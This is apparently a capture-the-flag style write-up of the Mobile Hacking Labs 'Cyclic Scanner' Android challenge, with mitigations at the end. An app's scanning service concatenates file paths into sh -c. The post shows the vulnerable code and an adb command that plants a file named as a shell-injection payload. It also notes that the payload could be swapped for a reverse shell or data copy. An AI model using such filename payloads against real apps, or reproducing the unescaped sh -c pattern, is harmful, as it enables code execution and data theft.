---
title: "Cyclic Scanner - Mobile Hacking Labs (Command Injection via Filename → RCE)"
published: 2026-01-17
description: "A full walkthrough of the Mobile Hacking Labs Cyclic Scanner challenge: a background file-scanning service builds a shell command by concatenating each file's path into sh -c, so a file whose name contains shell metacharacters injects and runs arbitrary commands as the app - a plant-a-file RCE."
image: "/img/certs/mhl/cyclic-scanner.jpg"
tags: [android, mobile-hacking-lab, mhl, command-injection, services, rce, reverse-engineering]
category: "mobile"
chain: ["Foreground scan service", "Filename into sh -c", "Command injection", "RCE as the app"]
draft: false
---

## The challenge

Cyclic Scanner is a Mobile Hacking Labs challenge about **services**. The target app is `com.mobilehackinglab.cyclicscanner`, a pretend antivirus that runs a background foreground-service to scan every file on external storage "regularly" (and refuses to be stopped - *"for your own safety"*). The goal is to find a weakness in that service and reach code execution. The bug is a lovely one: the scanner shells out to hash each file, and it builds that shell command by concatenating the **file name** - which the attacker controls.

Tools: **jadx-gui** for the static review, and **adb** to plant the file.

## How the app behaves

On launch the app demands **Manage All Files Access**, then shows an "Enable Scanner" switch. Flipping it on starts `ScanService` (a foreground service) which walks `/sdcard` every few seconds and "scans" each file. The switch cannot be turned off. So there is a privileged, always-running service chewing through attacker-writable storage - a promising target.

## Reading the service in jadx-gui

Open the APK in **jadx-gui**. `ScanService` is **not** exported, so we cannot start it with an intent - but we do not need to; the user starts it, and it processes files we can write. The manifest confirms the storage reach:

```xml
<uses-permission android:name="android.permission.MANAGE_EXTERNAL_STORAGE"/>
<uses-permission android:name="android.permission.FOREGROUND_SERVICE"/>
<service android:name="com.mobilehackinglab.cyclicscanner.scanner.ScanService" android:exported="false"/>
```

`ScanService` (via a `Handler` loop) walks external storage and hands each readable file to `ScanEngine.scanFile()`:

```java
File root = Environment.getExternalStorageDirectory();
for (File file : FilesKt.walk(root)) {
    if (file.canRead() && file.isFile()) {
        boolean safe = ScanEngine.INSTANCE.scanFile(file);   // <-- the sink
    }
}
```

## The vulnerable sink

`ScanEngine.scanFile()` hashes the file by invoking `toybox sha1sum` through `sh -c` - and it builds that command by **string concatenation** of the file's absolute path:

```java
String command = "toybox sha1sum " + file.getAbsolutePath();   // path concatenated
Process p = new ProcessBuilder()
    .command("sh", "-c", command)                              // run through a shell
    .directory(Environment.getExternalStorageDirectory())
    .redirectErrorStream(true)
    .start();
```

`ProcessBuilder.command("sh","-c", command)` hands the whole string to a shell. The file path is never escaped, so any shell metacharacter in a **file name** is interpreted by `sh`. The scanner is effectively running `sh -c "toybox sha1sum <attacker-controlled-name>"` on every file it finds.

## The vulnerability

- The scan engine builds a shell command by **concatenating the file path** and runs it with `sh -c`.
- File names on external storage are **attacker-controlled** (any app, or `adb`, can create them).
- A file whose name contains `;`, `&&`, `|`, backticks, etc. breaks out of `sha1sum` and runs arbitrary commands - **RCE in the app's context**, triggered simply by the service scanning our file.

## Exploiting it

We do not inject an intent or write any code - we just create a file whose **name is a payload**. The semicolons terminate the intended `sha1sum` and run our command:

```bash
# create a file on /sdcard whose name is a shell-injection payload
adb shell "cd /sdcard && touch '; touch exploitTest.txt;'"
```

When the service scans it, the executed shell line becomes:

```bash
sh -c "toybox sha1sum /sdcard/; touch exploitTest.txt;"
```

so `touch exploitTest.txt` runs as the app.

## Running it

1. Plant the malicious filename on `/sdcard` (command above).
2. Open the app and flip **Enable Scanner** on - the service walks `/sdcard` and reaches our file.
3. Verify the injected command executed:

```bash
adb shell ls /sdcard
# Alarms  Android  Download  Pictures  exploitTest.txt   <-- created by the injection
```

`exploitTest.txt` exists, proving the shell ran our command. Swap `touch …` for a reverse shell or data copy and it is full RCE as the app UID - reached by nothing more than writing a cleverly named file.

## Mitigations

- **Never build shell commands by concatenation.** Hash files with Java's `MessageDigest` (no shell at all), or if a process must be spawned, pass arguments as a separate array and never through `sh -c`.
- **Treat file names as untrusted input** - they come from shared storage that any app can write to.
- **Drop `MANAGE_EXTERNAL_STORAGE`** unless essential; scanning all of external storage with a shell is exactly what turns a filename into code execution.
